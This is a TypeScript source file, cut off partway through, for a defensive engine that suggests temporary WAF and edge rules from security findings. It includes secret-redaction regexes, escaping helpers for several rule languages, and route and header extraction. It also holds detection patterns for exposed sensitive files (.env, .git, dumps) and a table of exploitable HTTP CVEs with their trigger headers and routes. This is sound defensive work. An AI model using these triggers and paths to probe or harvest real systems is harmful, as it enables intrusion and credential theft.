// Deterministic Smart WAF Rule Suggestion Engine.
// Non-negotiable framing: every WAF or edge rule generated here is a TEMPORARY MITIGATION
// (virtual patch / perimeter control), NEVER a remediation. It does not fix underlying code
// or configuration root causes, does not close findings, and does not pause SLA clocks.
// Pure TypeScript with zero database, filesystem, or network side effects.

import { z } from 'zod';
import { SEVERITIES, type Severity } from './enums.js';
import {
  MITIGATION_CLASSIFICATION,
  MITIGATION_DISCLAIMER,
  NATIVE_WAF_PROVIDERS,
  defaultFollowupPriorityForSeverity,
  falsePositiveRiskSchema,
  maxMitigationTtlDaysForSeverity,
  mitigationKindSchema,
  nativeWafProviderSchema,
  recommendedFollowupBlueprintSchema,
  recommendedFollowupDueDaysForSeverity,
  recommendedMitigationTtlDaysForSeverity,
  remediationFollowupPrioritySchema,
  remediationKindSchema,
  type FalsePositiveRisk,
  type MitigationKind,
  type NativeWafProvider,
  type RecommendedFollowupBlueprint,
  type RemediationKind,
} from './remediation-followups.js';
import type { UntrustedText } from './untrusted.js';

export const WAF_ATTACK_CLASSES = [
  'sql_injection',
  'cross_site_scripting',
  'ssrf',
  'path_traversal',
  'command_injection_rce',
  'xxe_xml_injection',
  'auth_bypass_missing_auth',
  'credential_stuffing_rate_abuse',
  'open_redirect',
  'graphql_abuse',
  'sensitive_endpoint_exposure',
  'deserialization_prototype_pollution',
  'crlf_header_smuggling',
  'cors_csrf_guard',
  'cve_http_virtual_patch',
] as const;
export type WafAttackClass = (typeof WAF_ATTACK_CLASSES)[number];
export const wafAttackClassSchema = z.enum(WAF_ATTACK_CLASSES);

export const WAF_HTTP_METHODS = [
  'GET',
  'POST',
  'PUT',
  'PATCH',
  'DELETE',
  'HEAD',
  'OPTIONS',
] as const;
export type WafHttpMethod = (typeof WAF_HTTP_METHODS)[number];

export type MaybeUntrustedText = string | UntrustedText | null | undefined;
export type MaybeUntrustedJson =
  Readonly<Record<string, unknown>> | UntrustedText | string | null | undefined;

export interface WafFindingInput {
  readonly id?: string | null | undefined;
  readonly rule_id: string;
  readonly source?: string | null | undefined;
  readonly title?: MaybeUntrustedText;
  readonly description?: MaybeUntrustedText;
  readonly remediation?: MaybeUntrustedText;
  readonly location?: MaybeUntrustedJson;
  readonly evidence?: MaybeUntrustedJson;
  readonly asset_key?: string | null | undefined;
  readonly asset_kind?: string | null | undefined;
  readonly severity?: string | null | undefined;
}

export const wafExtractedContextSchema = z.strictObject({
  route_path: z.string().nullable(),
  http_method: z.enum(WAF_HTTP_METHODS).nullable(),
  parameter_name: z.string().nullable(),
  header_name: z.string().nullable(),
  hostname: z.string().nullable(),
  content_type: z.string().nullable(),
  cve_id: z.string().nullable(),
  package_name: z.string().nullable(),
  source_file: z.string().nullable(),
  caveats: z.array(z.string()),
});
export type WafExtractedContext = z.output<typeof wafExtractedContextSchema>;

export const wafProviderRuleSchema = z.strictObject({
  provider: nativeWafProviderSchema,
  provider_label: z.string(),
  mitigation_kind: mitigationKindSchema,
  rule_name: z.string().min(1).max(200),
  target_scope: z.string().min(1).max(500),
  core_expression: z.string().min(1).max(8000),
  audit_action: z.string().min(1).max(120),
  enforce_action: z.string().min(1).max(120),
  audit_expression: z.string().min(1).max(8000),
  enforce_expression: z.string().min(1).max(8000),
  terraform_snippet: z.string().max(8000).nullable(),
  modsecurity_rule_id: z.int().min(990100).max(999999).nullable(),
  false_positive_risk: falsePositiveRiskSchema,
  false_positive_notes: z.array(z.string()).min(1),
  coverage_gaps: z.array(z.string()).min(1),
  rollout_steps: z.array(z.string()).min(1),
  rollback_guidance: z.string().min(1),
  recommended_ttl_days: z.int().min(1).max(90),
});
export type WafProviderRule = z.output<typeof wafProviderRuleSchema>;

export const wafMitigationSuggestionSchema = z.strictObject({
  classification: z.literal(MITIGATION_CLASSIFICATION),
  is_remediation: z.literal(false),
  remediation_required: z.literal(true),
  mitigation_disclaimer: z.string().min(1),
  waf_applicable: z.boolean(),
  applicability_reason: z.string().min(1),
  attack_class: wafAttackClassSchema.nullable(),
  mitigation_kind: mitigationKindSchema.nullable(),
  severity: z.enum(SEVERITIES),
  recommended_ttl_days: z.int().min(1).max(90),
  max_ttl_days: z.int().min(1).max(90),
  extracted_context: wafExtractedContextSchema,
  rules: z.array(wafProviderRuleSchema),
  recommended_followup: recommendedFollowupBlueprintSchema,
});
export type WafMitigationSuggestion = z.output<typeof wafMitigationSuggestionSchema>;

export interface WafApplicabilityAssessment {
  readonly waf_applicable: boolean;
  readonly applicability_reason: string;
  readonly attack_class: WafAttackClass | null;
  readonly mitigation_kind: MitigationKind | null;
  readonly non_waf_category:
    | 'leaked_secret'
    | 'supply_chain_ci'
    | 'pqc_crypto'
    | 'desktop_local_binary'
    | 'dev_test_dependency'
    | 'internal_iam_host_db'
    | 'unclassified_non_http'
    | null;
}

// ---------------------------------------------------------------------------
// Secret Scrubbing & Strict ASCII Sanitization (Linear-Time Patterns)
// ---------------------------------------------------------------------------

const REDACTED = '[REDACTED]';

const PREFIXED_SECRET_RE =
  /\b(?:gh[pousr]_[A-Za-z0-9]{16,}|github_pat_[A-Za-z0-9_]{20,}|(?:sk|rk)_(?:live|test)_[A-Za-z0-9]{16,}|whsec_[A-Za-z0-9]{16,}|sk-(?:proj|ant|or-v1)-[A-Za-z0-9_-]{12,}|sk-[A-Za-z0-9]{24,}|(?:AKIA|ASIA)[0-9A-Z]{16}|AIza[0-9A-Za-z_-]{30,}|xox[baprs]-[A-Za-z0-9-]{10,}|glpat-[A-Za-z0-9_-]{16,}|npm_[A-Za-z0-9]{20,}|pypi-[A-Za-z0-9_-]{20,}|SG\.[A-Za-z0-9_-]{16,}\.[A-Za-z0-9_-]{16,}|(?:panoptes|pansl)_[A-Za-z0-9_-]{12,}|age-secret-key-1[a-z0-9]{20,})/g;

const JWT_RE = /\beyJ[A-Za-z0-9_-]{8,}\.eyJ[A-Za-z0-9_-]{8,}\.[A-Za-z0-9_-]*\b/g;
const URL_CREDS_RE = /([a-z][a-z0-9+.-]{0,15}:\/\/)([^/\s@:]+:[^/\s@]+)@/gi;
const BEARER_RE = /\b(?:Bearer|Basic)[ \t]+[A-Za-z0-9._~+/=-]{12,}/gi;
const PEM_RE =
  /-----BEGIN [A-Z0-9 ]{0,40}PRIVATE KEY-----[\s\S]{0,4096}?-----END [A-Z0-9 ]{0,40}PRIVATE KEY-----/g;
const KV_SECRET_RE =
  /(["']?)\b(password|passwd|passphrase|secret|client[_-]?secret|api[_-]?key|apikey|access[_-]?key|secret[_-]?key|private[_-]?key|token|auth[_-]?token|access[_-]?token|refresh[_-]?token|bearer[_-]?token|session[_-]?token|signing[_-]?key|database[_-]?url|connection[_-]?string|dsn)\1[ \t]*([:=])[ \t]*(?:"(?:\\[^\r\n]|[^"\\\r\n])*"|'(?:\\[^\r\n]|[^'\\\r\n])*'|[^\s,;}\]]+)/gi;
const LONG_HEX_SECRET_RE = /\b[0-9a-f]{40,}\b/gi;
const QUERY_SECRET_PARAM_RE =
  /([?&](?:token|access_token|api_key|apikey|key|secret|sig|signature|auth|password|passwd)=)([^&#\s]{8,})/gi;

function toPrintableAscii(raw: string, allowNewlines: boolean): string {
  let out = '';
  for (let i = 0; i < raw.length; i += 1) {
    const code = raw.charCodeAt(i);
    if (code >= 0x20 && code <= 0x7e) {
      out += raw[i] ?? '';
    } else if (allowNewlines && code === 0x0a) {
      out += '\n';
    } else if (code === 0x09 || code === 0x0d || (!allowNewlines && code === 0x0a)) {
      out += ' ';
    }
  }
  return out;
}

/**
 * Scrubs credential shapes, bearer tokens, JWTs, PEM blocks, URL credentials, and
 * non-ASCII/control characters from untrusted evidence strings before inspection or reuse.
 */
export function scrubSensitiveEvidence(raw: string): string {
  const bounded = raw.length > 16_000 ? raw.slice(0, 16_000) : raw;
  const scrubbed = bounded
    .replace(PEM_RE, REDACTED)
    .replace(PREFIXED_SECRET_RE, REDACTED)
    .replace(JWT_RE, REDACTED)
    .replace(URL_CREDS_RE, `$1${REDACTED}@`)
    .replace(BEARER_RE, `Bearer ${REDACTED}`)
    .replace(KV_SECRET_RE, `$1$2$1$3${REDACTED}`)
    .replace(QUERY_SECRET_PARAM_RE, `$1${REDACTED}`)
    .replace(LONG_HEX_SECRET_RE, REDACTED);
  return toPrintableAscii(scrubbed, true);
}

export function sanitizeAsciiSingleLine(raw: string, maxLen: number): string {
  const cleaned = toPrintableAscii(scrubSensitiveEvidence(raw), false).replace(/\s+/g, ' ').trim();
  if (cleaned.length <= maxLen) return cleaned;
  return cleaned.slice(0, Math.max(1, maxLen)).trim();
}

function looksSecretLike(value: string): boolean {
  if (value.includes(REDACTED)) return true;
  if (scrubSensitiveEvidence(value).includes(REDACTED)) return true;
  return false;
}

// ---------------------------------------------------------------------------
// Provider-Specific Escaping Primitives (Defense-in-Depth, Zero Injection)
// ---------------------------------------------------------------------------

function stripNonPrintableAscii(value: string): string {
  return toPrintableAscii(value, false);
}

/** Escapes a string literal for Cloudflare Ruleset Engine Wirefilter double-quoted strings. */
export function escapeWirefilterString(value: string): string {
  return stripNonPrintableAscii(value).replaceAll('\\', '\\\\').replaceAll('"', '\\"');
}

/** Escapes a string literal for double-quoted YAML scalar values. */
function escapeYamlDoubleQuotedString(value: string): string {
  return stripNonPrintableAscii(value).replaceAll('\\', '\\\\').replaceAll('"', '\\"');
}

/** Escapes a string literal for Terraform HCL double-quoted strings (including `${` / `%{`). */
export function escapeHclString(value: string): string {
  return stripNonPrintableAscii(value)
    .replaceAll('\\', '\\\\')
    .replaceAll('"', '\\"')
    .replaceAll('${', () => '$${')
    .replaceAll('%{', () => '%%{');
}

/** Escapes regex metacharacters for safe literal matching inside PCRE/RE2/Rust regexes. */
function escapeRegexLiteral(value: string): string {
  return stripNonPrintableAscii(value).replace(/[.*+?^${}()|[\]\\]/g, '\\$&');
}

/** Validates and cleans a string before embedding inside structured AWS WAFv2 JSON objects. */
export function escapeAwsWafJsonString(value: string): string {
  return stripNonPrintableAscii(value);
}

/** Escapes a literal argument inside ModSecurity SecRule quoted operator/action strings. */
export function escapeModSecurityLiteral(value: string): string {
  return stripNonPrintableAscii(value)
    .replaceAll('\\', '\\\\')
    .replaceAll('"', '\\"')
    .replaceAll("'", "\\'")
    .replaceAll('%', '\\%')
    .replaceAll(';', '\\;')
    .replaceAll('#', '\\#');
}

/** Escapes a literal string for safe inclusion inside a ModSecurity PCRE `@rx` regex. */
export function escapeModSecurityRegex(value: string): string {
  const regexEscaped = stripNonPrintableAscii(value).replace(/[.*+?^${}()|[\]\\/]/g, '\\$&');
  return regexEscaped
    .replaceAll('"', '\\"')
    .replaceAll("'", "\\'")
    .replaceAll('%', '\\%')
    .replaceAll(';', '\\;');
}

/**
 * Escapes a literal value for NGINX configuration directives. Strips control chars, whitespace,
 * braces, quotes, semicolons, hashes, backslashes, and NGINX variable `$` expansion.
 */
export function escapeNginxLiteral(value: string): string {
  return stripNonPrintableAscii(value).replace(/[\s;"'`\\${}#]/g, '');
}

/** Escapes a literal string for safe inclusion inside an NGINX regex matcher (`~*`). */
export function escapeNginxRegex(value: string): string {
  const stripped = stripNonPrintableAscii(value).replace(/[\s;"'`{}#]/g, '');
  return stripped.replace(/[.*+?^${}()|[\]\\/]/g, '\\$&');
}

/** Escapes a string literal for Google Cloud Armor single-quoted CEL expressions. */
export function escapeCloudArmorCelString(value: string): string {
  return stripNonPrintableAscii(value).replaceAll('\\', '\\\\').replaceAll("'", "\\'");
}

/**
 * Escapes a literal value for Fastly VCL double-quoted strings. Fastly VCL double-quoted
 * strings do not interpret `\"` as an escaped quote, so quotes, backslashes, braces, and
 * semicolons are neutralized to make VCL string or block breakout impossible.
 */
export function escapeVclString(value: string): string {
  return stripNonPrintableAscii(value)
    .replaceAll('\\', '/')
    .replaceAll('"', '%22')
    .replaceAll('{', '')
    .replaceAll('}', '')
    .replaceAll(';', '');
}

/**
 * Escapes a literal string for safe inclusion inside a Fastly VCL PCRE regex (`~ "..."`).
 * Encodes double quotes as `\x22` so VCL string delimiters can never be broken.
 */
export function escapeVclRegex(value: string): string {
  return stripNonPrintableAscii(value)
    .replace(/[.*+?^${}()|[\]\\/]/g, '\\$&')
    .replaceAll('"', '\\x22');
}

/** Sanitizes an HTTP header identifier for Fastly VCL `req.http.<Header>` access. */
function escapeVclHeaderIdentifier(value: string): string {
  const cleaned = stripNonPrintableAscii(value).replace(/[^A-Za-z0-9_-]/g, '');
  return cleaned.length > 0 ? cleaned : 'X-Custom-Header';
}

/** Escapes a string literal for Envoy Lua 5.1/LuaJIT double-quoted or single-quoted strings. */
export function escapeLuaString(value: string): string {
  return stripNonPrintableAscii(value)
    .replaceAll('\\', '\\\\')
    .replaceAll('"', '\\"')
    .replaceAll("'", "\\'");
}

/** Escapes a string literal for Envoy/Istio double-quoted YAML scalars. */
export function escapeEnvoyYamlString(value: string): string {
  return escapeYamlDoubleQuotedString(value);
}

/** Escapes a literal string for Envoy RE2 (`google_re2`) `safe_regex` inside double-quoted YAML. */
export function escapeEnvoyRegex(value: string): string {
  return escapeYamlDoubleQuotedString(escapeRegexLiteral(value));
}

/** Escapes multiline content embedded in a Terraform HCL heredoc (`<<-DELIMITER`). */
export function escapeHclHeredoc(value: string, delimiter = 'VCL'): string {
  const ascii = toPrintableAscii(value, true)
    .replaceAll('${', () => '$${')
    .replaceAll('%{', () => '%%{');
  return ascii
    .split('\n')
    .map((line) => (line.trim() === delimiter ? `# ${line}` : line))
    .join('\n');
}

// ---------------------------------------------------------------------------
// Strict Allowlist Context Extraction
// ---------------------------------------------------------------------------

const SAFE_ROUTE_PATH_RE = /^\/[A-Za-z0-9._/-]{0,120}$/;
const SAFE_PARAM_NAME_RE = /^[A-Za-z_][A-Za-z0-9_.-]{0,63}$/;
const SAFE_HEADER_NAME_RE = /^[A-Za-z][A-Za-z0-9-]{1,63}$/;
const SAFE_HOSTNAME_RE =
  /^[a-z0-9](?:[a-z0-9-]{0,61}[a-z0-9])?(?:\.[a-z0-9](?:[a-z0-9-]{0,61}[a-z0-9])?)+$/;
const SAFE_CONTENT_TYPE_RE = /^[a-z0-9][a-z0-9.+-]{0,31}\/[a-z0-9][a-z0-9.+-]{0,63}$/;
const SAFE_CVE_RE = /\b(CVE-\d{4}-\d{4,7}|GHSA-[a-z0-9]{4}-[a-z0-9]{4}-[a-z0-9]{4})\b/i;
const SAFE_PACKAGE_RE = /^(?:@[a-z0-9][a-z0-9._-]{0,63}\/)?[A-Za-z0-9][A-Za-z0-9._-]{0,100}$/;
const SAFE_SOURCE_FILE_RE = /^[A-Za-z0-9][A-Za-z0-9._/-]{0,180}$/;

const SOURCE_CODE_EXT_RE =
  /\.(?:ts|tsx|js|jsx|mjs|cjs|py|go|java|kt|rs|rb|cs|cpp|c|h|hpp|swift|tf|tfvars|hcl|yaml|yml|toml|lock|md|txt)$/i;

const SENSITIVE_HTTP_EXT_RE =
  /(?:\/\.env(?:\.[a-z0-9_-]+)?|\/\.git(?:\/[a-z0-9._/-]+)?|\/(?:swagger|openapi)\.(?:json|ya?ml)|\.(?:bak|backup|old|orig|sql|dump|zip|tar\.gz|tgz|swp|phpinfo))$/i;

const DISALLOWED_SYNTAX_CHARS_RE = /[\r\n\0"'`\\;{}()[\]$<>|&*?]/;

function unwrapText(value: MaybeUntrustedText): string {
  if (typeof value === 'string') return value;
  if (value && typeof value === 'object' && typeof value.text === 'string') {
    return value.text;
  }
  return '';
}

function unwrapObject(value: MaybeUntrustedJson): Record<string, unknown> {
  if (value === null || value === undefined) return {};
  if (typeof value === 'string') {
    if (value.length > 32_000) return {};
    try {
      const parsed: unknown = JSON.parse(value);
      return parsed && typeof parsed === 'object' && !Array.isArray(parsed)
        ? (parsed as Record<string, unknown>)
        : {};
    } catch {
      return {};
    }
  }
  if ('untrusted' in value && value.untrusted === true && typeof value.text === 'string') {
    return unwrapObject(value.text);
  }
  return value;
}

function readStringField(obj: Record<string, unknown>, keys: readonly string[]): string | null {
  for (const key of keys) {
    const val = obj[key];
    if (typeof val === 'string' && val.trim().length > 0) {
      return val.trim();
    }
  }
  return null;
}

function normalizeSeverity(raw: string | null | undefined): Severity {
  const lowered = (raw ?? '').trim().toLowerCase();
  if ((SEVERITIES as readonly string[]).includes(lowered)) {
    return lowered as Severity;
  }
  return 'medium';
}

function validateAndNormalizeRoute(
  raw: string,
  caveats: string[],
  allowSensitiveFileExt: boolean
): string | null {
  const trimmed = raw.trim();
  if (trimmed.length === 0) return null;

  // Reject secrets embedded in URLs/paths immediately.
  if (looksSecretLike(trimmed)) {
    caveats.push(
      'Rejected route path containing credential-shaped data; broadened rule scope to path-generic matching.'
    );
    return null;
  }

  // Extract pathname if a full http(s) URL was passed.
  let candidate = trimmed;
  if (/^https?:\/\//i.test(candidate)) {
    try {
      const parsed = new URL(candidate);
      candidate = parsed.pathname;
    } catch {
      caveats.push(
        'Rejected malformed URL route candidate; broadened rule scope to path-generic matching.'
      );
      return null;
    }
  }

  // Strip query string and fragment before validating route path.
  const qIdx = candidate.search(/[?#]/);
  if (qIdx >= 0) {
    candidate = candidate.slice(0, qIdx);
  }

  if (!candidate.startsWith('/')) {
    return null;
  }

  // Reject path traversal or control characters before any normalization.
  if (candidate.includes('..') || candidate.includes('//') || candidate.includes('\0')) {
    caveats.push(
      'Rejected route path containing traversal or control characters; broadened rule scope to path-generic matching.'
    );
    return null;
  }

  // Normalize parameterized framework segments like /api/v1/orders/:id or /api/v1/orders/{orderId}.
  const segments = candidate.split('/');
  const normalizedSegments: string[] = [''];
  let wasParameterized = false;
  for (let i = 1; i < segments.length; i += 1) {
    const seg = segments[i] ?? '';
    if (seg === '') continue;
    if (
      /^:[A-Za-z_][A-Za-z0-9_]{0,40}$/.test(seg) ||
      /^\{[A-Za-z_][A-Za-z0-9_]{0,40}\}$/.test(seg)
    ) {
      wasParameterized = true;
      break;
    }
    if (DISALLOWED_SYNTAX_CHARS_RE.test(seg) || !/^[A-Za-z0-9._-]+$/.test(seg)) {
      caveats.push(
        'Rejected unsafe route path containing disallowed syntax characters; broadened rule scope to path-generic matching.'
      );
      return null;
    }
    normalizedSegments.push(seg);
  }

  let finalRoute = normalizedSegments.length <= 1 ? '/' : normalizedSegments.join('/');
  if (wasParameterized && finalRoute !== '/' && !finalRoute.endsWith('/')) {
    finalRoute += '/';
  }

  if (
    !allowSensitiveFileExt &&
    SOURCE_CODE_EXT_RE.test(finalRoute) &&
    !SENSITIVE_HTTP_EXT_RE.test(finalRoute)
  ) {
    return null;
  }

  if (!SAFE_ROUTE_PATH_RE.test(finalRoute)) {
    caveats.push(
      'Rejected route path exceeding strict ASCII allowlist; broadened rule scope to path-generic matching.'
    );
    return null;
  }

  if (finalRoute === '/') {
    if (wasParameterized) {
      caveats.push('Route began with a dynamic path parameter; using path-generic scope.');
    }
    return null;
  }

  if (wasParameterized) {
    caveats.push(`Parameterized route segment normalized to static path prefix '${finalRoute}'.`);
  }

  return finalRoute;
}

function validateHttpMethod(raw: string | null): WafHttpMethod | null {
  if (!raw) return null;
  const upper = raw.trim().toUpperCase();
  if ((WAF_HTTP_METHODS as readonly string[]).includes(upper)) {
    return upper as WafHttpMethod;
  }
  return null;
}

function validateParamName(raw: string | null, caveats: string[]): string | null {
  if (!raw) return null;
  const trimmed = raw.trim();
  if (looksSecretLike(trimmed) || DISALLOWED_SYNTAX_CHARS_RE.test(trimmed)) {
    caveats.push('Rejected unsafe parameter name containing disallowed characters.');
    return null;
  }
  if (!SAFE_PARAM_NAME_RE.test(trimmed)) {
    caveats.push('Rejected parameter name outside strict ASCII identifier allowlist.');
    return null;
  }
  return trimmed;
}

function validateHeaderName(raw: string | null, caveats: string[]): string | null {
  if (!raw) return null;
  const trimmed = raw.trim().toLowerCase();
  if (looksSecretLike(trimmed) || DISALLOWED_SYNTAX_CHARS_RE.test(trimmed)) {
    caveats.push('Rejected unsafe header name containing disallowed characters.');
    return null;
  }
  if (!SAFE_HEADER_NAME_RE.test(trimmed)) {
    caveats.push('Rejected header name outside strict RFC 7230 token allowlist.');
    return null;
  }
  return trimmed;
}

function validateHostname(raw: string | null, caveats: string[]): string | null {
  if (!raw) return null;
  let candidate = raw.trim().toLowerCase();
  if (looksSecretLike(candidate)) {
    caveats.push('Rejected hostname containing credential-shaped data.');
    return null;
  }
  if (/^https?:\/\//i.test(candidate)) {
    try {
      candidate = new URL(candidate).hostname.toLowerCase();
    } catch {
      caveats.push('Rejected malformed URL hostname.');
      return null;
    }
  }
  if (DISALLOWED_SYNTAX_CHARS_RE.test(candidate)) {
    caveats.push('Rejected unsafe hostname containing disallowed syntax characters.');
    return null;
  }
  if (candidate.length > 128 || !SAFE_HOSTNAME_RE.test(candidate)) {
    return null;
  }
  return candidate;
}

function validateContentType(raw: string | null): string | null {
  if (!raw) return null;
  const base = raw.split(';')[0]?.trim().toLowerCase() ?? '';
  if (!SAFE_CONTENT_TYPE_RE.test(base)) return null;
  return base;
}

function extractRouteFromProse(
  text: string,
  caveats: string[],
  preferredRoute?: string | null
): {
  method: WafHttpMethod | null;
  route: string | null;
} {
  // Match explicit "POST /api/v1/orders" or "GET /admin/users" patterns.
  let firstMethodRoute: { method: WafHttpMethod | null; route: string } | null = null;
  for (const methodRouteMatch of text.matchAll(
    /\b(GET|POST|PUT|PATCH|DELETE|HEAD|OPTIONS)\s+(\/[A-Za-z0-9._:/{}-]{1,120})/g
  )) {
    if (methodRouteMatch[1] && methodRouteMatch[2]) {
      const method = validateHttpMethod(methodRouteMatch[1]);
      const localCaveats: string[] = [];
      const route = validateAndNormalizeRoute(methodRouteMatch[2], localCaveats, false);
      if (route) {
        if (preferredRoute && route === preferredRoute) {
          caveats.push(...localCaveats);
          return { method, route };
        }
        if (!firstMethodRoute) {
          caveats.push(...localCaveats);
          firstMethodRoute = { method, route };
        }
      }
    }
  }
  if (firstMethodRoute) {
    return firstMethodRoute;
  }

  // Match explicit sensitive endpoints like /.env, /.git, /actuator, /swagger, /graphql, /api/...
  const pathCandidates = text.match(/(?:^|[\s(`'"])(\/[A-Za-z0-9._:/{}-]{2,120})/g);
  if (pathCandidates) {
    for (const rawMatch of pathCandidates) {
      const cleaned = rawMatch.replace(/^[\s(`'"]/, '').replace(/[.,;:)'"`]+$/, '');
      if (
        /^\/(?:api|v[0-9]+|admin|auth|login|signin|oauth|graphql|webhook|webhooks|internal|debug|metrics|actuator|swagger|api-docs|pprof|phpinfo|server-status|share|upload|uploads|files|download|redirect|callback|proxy|fetch|render|xml|soap|\.env|\.git)(?:\/|$|\.)/i.test(
          cleaned
        )
      ) {
        const route = validateAndNormalizeRoute(cleaned, caveats, true);
        if (route) return { method: null, route };
      }
    }
  }
  return { method: null, route: null };
}

function extractParamFromProse(text: string, caveats: string[]): string | null {
  const match = text.match(
    /\b(?:query\s+)?(?:param(?:eter)?|field)\s+['"`]?([A-Za-z_][A-Za-z0-9_.-]{0,40})['"`]?/i
  );
  if (match?.[1]) {
    return validateParamName(match[1], caveats);
  }
  return null;
}

function extractHeaderFromProse(text: string, caveats: string[]): string | null {
  const knownHeaderMatch = text.match(
    /\b(x-middleware-subrequest|x-original-url|x-rewrite-url|x-forwarded-host|x-forwarded-for|x-http-method-override|transfer-encoding|content-length|origin|referer|sec-fetch-site)\b/i
  );
  if (knownHeaderMatch?.[1]) {
    return validateHeaderName(knownHeaderMatch[1], caveats);
  }
  const genericHeaderMatch = text.match(/\bheader\s+['"`]?([A-Za-z][A-Za-z0-9-]{2,40})['"`]?/i);
  if (genericHeaderMatch?.[1]) {
    return validateHeaderName(genericHeaderMatch[1], caveats);
  }
  return null;
}

/**
 * Safely extracts concrete HTTP route, method, parameter, header, hostname, content-type,
 * and advisory identifiers from untrusted finding fields using strict ASCII allowlists.
 */
export function extractWafContext(finding: WafFindingInput): WafExtractedContext {
  const caveats: string[] = [];
  const location = unwrapObject(finding.location);
  const evidence = unwrapObject(finding.evidence);

  const rawTitle = unwrapText(finding.title);
  const rawDescription = unwrapText(finding.description);
  const scrubbedText = `${scrubSensitiveEvidence(rawTitle)}\n${scrubSensitiveEvidence(rawDescription)}`;

  // 1. Source file path (for root-cause remediation follow-up, never treated as HTTP route unless sensitive endpoint).
  let sourceFile: string | null = null;
  const rawLocationPath = readStringField(location, ['file', 'file_path', 'path']);
  if (rawLocationPath && !rawLocationPath.startsWith('/')) {
    if (looksSecretLike(rawLocationPath)) {
      caveats.push('Rejected source file path containing credential-shaped data.');
    } else if (SAFE_SOURCE_FILE_RE.test(rawLocationPath)) {
      sourceFile = rawLocationPath;
    }
  }

  // 2. Route path (prefer explicit structured route/endpoint/uri/url fields first).
  let routePath: string | null = null;
  const structuredRoute =
    readStringField(location, ['route', 'endpoint', 'url_path', 'uri', 'url']) ??
    readStringField(evidence, ['route', 'endpoint', 'url_path', 'uri', 'url']);

  if (structuredRoute) {
    routePath = validateAndNormalizeRoute(structuredRoute, caveats, true);
  } else if (rawLocationPath && rawLocationPath.startsWith('/')) {
    routePath = validateAndNormalizeRoute(rawLocationPath, caveats, false);
  }

  // 3. HTTP method.
  let httpMethod =
    validateHttpMethod(readStringField(location, ['method', 'http_method'])) ??
    validateHttpMethod(readStringField(evidence, ['method', 'http_method']));

  if (!routePath || !httpMethod) {
    const proseCaveats: string[] = [];
    const proseExtracted = extractRouteFromProse(scrubbedText, proseCaveats, routePath);
    if (!routePath && proseExtracted.route) {
      routePath = proseExtracted.route;
      caveats.push(...proseCaveats);
    }
    // Reuse a prose-derived HTTP method ONLY when its associated route matches the selected routePath.
    if (
      !httpMethod &&
      proseExtracted.method &&
      proseExtracted.route !== null &&
      routePath !== null &&
      proseExtracted.route === routePath
    ) {
      httpMethod = proseExtracted.method;
    }
  }

  // 4. Parameter name.
  const structuredParam =
    readStringField(location, ['parameter', 'param', 'query_param', 'field']) ??
    readStringField(evidence, ['parameter', 'param', 'query_param', 'field']);
  let parameterName = validateParamName(structuredParam, caveats);
  if (!parameterName) {
    parameterName = extractParamFromProse(scrubbedText, caveats);
  }

  // 5. Header name.
  const structuredHeader =
    readStringField(location, ['header', 'header_name']) ??
    readStringField(evidence, ['header', 'header_name']);
  let headerName = validateHeaderName(structuredHeader, caveats);
  if (!headerName) {
    headerName = extractHeaderFromProse(scrubbedText, caveats);
  }

  // 6. Hostname.
  const structuredHost =
    readStringField(location, ['hostname', 'host', 'domain', 'url']) ??
    readStringField(evidence, ['hostname', 'host', 'domain', 'url']);
  let hostname = validateHostname(structuredHost, caveats);
  if (!hostname && finding.asset_key) {
    const assetKind = (finding.asset_kind ?? '').toLowerCase();
    if (
      assetKind === 'domain' ||
      assetKind === 'site' ||
      assetKind === 'edge_function' ||
      assetKind === 'runtime' ||
      assetKind === ''
    ) {
      hostname = validateHostname(finding.asset_key, caveats);
    }
  }
  if (!hostname) {
    const urlMatch = scrubbedText.match(/https?:\/\/([a-z0-9.-]{4,128})/i);
    if (urlMatch?.[1]) {
      hostname = validateHostname(urlMatch[1], caveats);
    }
  }

  // 7. Content-Type.
  const contentType = validateContentType(
    readStringField(location, ['content_type']) ?? readStringField(evidence, ['content_type'])
  );

  // 8. CVE / GHSA ID.
  const cveSource = `${finding.rule_id} ${readStringField(evidence, ['cve', 'advisory_id']) ?? ''} ${scrubbedText}`;
  const cveMatch = cveSource.match(SAFE_CVE_RE);
  const cveId = cveMatch?.[1] ? cveMatch[1].toUpperCase() : null;

  // 9. Package name.
  const rawPkg =
    readStringField(evidence, ['package', 'package_name']) ??
    readStringField(location, ['package']);
  const packageName =
    rawPkg && SAFE_PACKAGE_RE.test(rawPkg) && !looksSecretLike(rawPkg) ? rawPkg : null;

  // Deduplicate caveats cleanly.
  const uniqueCaveats = [...new Set(caveats)];

  return {
    route_path: routePath,
    http_method: httpMethod,
    parameter_name: parameterName,
    header_name: headerName,
    hostname,
    content_type: contentType,
    cve_id: cveId,
    package_name: packageName,
    source_file: sourceFile,
    caveats: uniqueCaveats,
  };
}

// ---------------------------------------------------------------------------
// Honest Applicability Gate & 15-Class Classifier
// ---------------------------------------------------------------------------

const KNOWN_HTTP_WEB_PACKAGES = new Set([
  'next',
  'nextjs',
  'express',
  'fastify',
  'koa',
  'hono',
  'django',
  'flask',
  'fastapi',
  'werkzeug',
  'starlette',
  'rails',
  'actionpack',
  'rack',
  'spring-web',
  'spring-webmvc',
  'spring-security',
  'spring-boot-starter-web',
  'tomcat',
  'apache-tomcat',
  'jetty',
  'netty',
  'struts',
  'struts2-core',
  'nginx',
  'envoy',
  'traefik',
  'caddy',
  'httpd',
  'apache2',
  'apollo-server',
  'graphql',
  'graphql-yoga',
  'multer',
  'busboy',
  'multiparty',
  'formidable',
  'undici',
  'wordpress',
  'drupal',
  'gin',
  'echo',
  'fiber',
  'php',
  'symfony',
  'laravel',
]);

const DEV_OR_BUILD_ONLY_PACKAGES = new Set([
  'vitest',
  'jest',
  'mocha',
  'chai',
  'eslint',
  'prettier',
  'typescript',
  'tsc',
  'tsx',
  'ts-node',
  'babel',
  '@babel/core',
  'storybook',
  'playwright',
  '@playwright/test',
  'cypress',
  'pytest',
  'mypy',
  'ruff',
  'flake8',
  'black',
  'isort',
  'tox',
  'husky',
  'lint-staged',
  'commitlint',
  'nodemon',
  'webpack-cli',
  'rollup',
  'esbuild',
]);

const KNOWN_HTTP_CVES: Readonly<
  Record<string, { header?: string; route?: string; summary: string }>
> = Object.freeze({
  'CVE-2025-29927': {
    header: 'x-middleware-subrequest',
    summary: 'Next.js middleware authorization bypass via x-middleware-subrequest header',
  },
  'CVE-2024-38816': {
    route: '/static/',
    summary: 'Spring Framework functional web path traversal via static resource routing',
  },
  'CVE-2024-4577': {
    summary: 'PHP-CGI argument injection via soft-hyphen query parameters',
  },
  'CVE-2023-44487': {
